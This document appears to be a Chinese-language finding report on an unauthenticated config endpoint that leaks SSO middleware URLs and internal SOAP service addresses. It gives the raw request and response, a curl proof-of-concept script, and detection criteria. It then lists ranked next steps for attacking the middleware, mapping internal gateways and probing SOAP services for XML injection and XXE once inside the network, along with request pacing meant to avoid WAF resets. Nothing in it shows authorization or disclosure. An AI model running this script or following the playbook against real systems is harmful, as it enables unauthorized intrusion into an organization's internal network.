## 未授权配置泄露：/api/infra/config/url_middleware/

### 请求（零凭据）
```
GET /api/infra/config/url_middleware/ HTTP/1.1
Host: <API_HOST>
Accept: application/json
```

### 实际响应（凭据与客户域名已脱敏）
```
HTTP/1.1 200 OK
Content-Type: application/json
（约 586 字节）

{
  "utiliza_middleware": true,
  "permite_login_nativo": false,
  "url_middleware": "https://<SSO_MIDDLEWARE_HOST>",
  "url_logout_middleware": "https://<PORTAL_HOST>/<PORTAL_PATH>",
  "url_api_middleware": "https://dircorp-<ENDPOINT>.<INTERNAL_DOMAIN>",
  "url_api_logout_middleware": "https://<PORTAL_HOST>/<PORTAL_PATH>/logout",
  "url_soap_corp_middleware": "http://ws-corp.<INTERNAL_DOMAIN>/EstruturaOrganizacionalService/EstruturaOrganizacionalService",
  "url_soap_cadastro_middleware": "http://ws-cadastro.<INTERNAL_DOMAIN>/CadastroService/CadastroService",
  "estilo_botao_login_middleware": "NENHUM"
}
```

### 对照（证明是单点配置失误，不是整站公开）
| 路径 | 结果 |
|---|---|
| /api/ | 401 USUARIO_NAO_AUTORIZADO |
| /api/infra/config/ | 401 USUARIO_NAO_AUTORIZADO |
| /api/infra/config/usa_serpro/ | 401 USUARIO_NAO_AUTORIZADO |
| /api/usuarios/validar_dados_iniciais/ | 401 USUARIO_NAO_AUTORIZADO |
| /api/infra/config/url_middleware/ | 200 + 上述 JSON |

### 公网可达性验证
- 泄露出的内部域名（ws-*.<INTERNAL_DOMAIN>、dircorp-<ENDPOINT>.<INTERNAL_DOMAIN>）公网解析均 NXDOMAIN，确认仅内网可达，属于内网拓扑泄露而非可直接访问的资产。

### 复现脚本
```bash
# 用法: bash poc.sh https://<API_HOST>
H="$1"; H="${H#http(s)://}"; H="${H%%/*}"
echo "== hit =="
curl -sS --noproxy '*' -i -H 'Accept: application/json' \
  "https://$H/api/infra/config/url_middleware/" | head -40
echo "== control =="
for p in /api/ /api/infra/config/ /api/infra/config/usa_serpro/; do
  code=$(curl -sS --noproxy '*' -o /dev/null -w '%{http_code}' "https://$H$p")
  echo "$code $p"; sleep 3
done
```

### 判据
1. 该端点 200 + application/json + 含 `utiliza_middleware`/`url_middleware` 键；
2. 同前缀兄弟端点 401，形成正反对照；
3. JSON 中 url_soap_* / url_api_middleware 指向内部域名（公网 NXDOMAIN）→ 判为内网拓扑泄露。

### 后续可动作（按价值排序）
1. `url_middleware` 主机单独做指纹与登录流程分析（redirect_uri/state/ticket）；
2. 从 `url_api_middleware` 的命名规律推断同族内网网关；
3. 取得任一内网落点后，按 `url_soap_*` 全路径直接取 WSDL，做 SOAPAction 枚举与 XML 注入/XXE 探测；
4. `permite_login_nativo=false` → 本应用自身登录接口无票据来源，优先打中间件。

### 环境/误判提示
- 抓包必须 `--noproxy '*'`；带代理抓到的「200 + HTML」是代理页，不是命中。
- 请求间隔 ≥3s，避免源站/WAF 触发连接重置。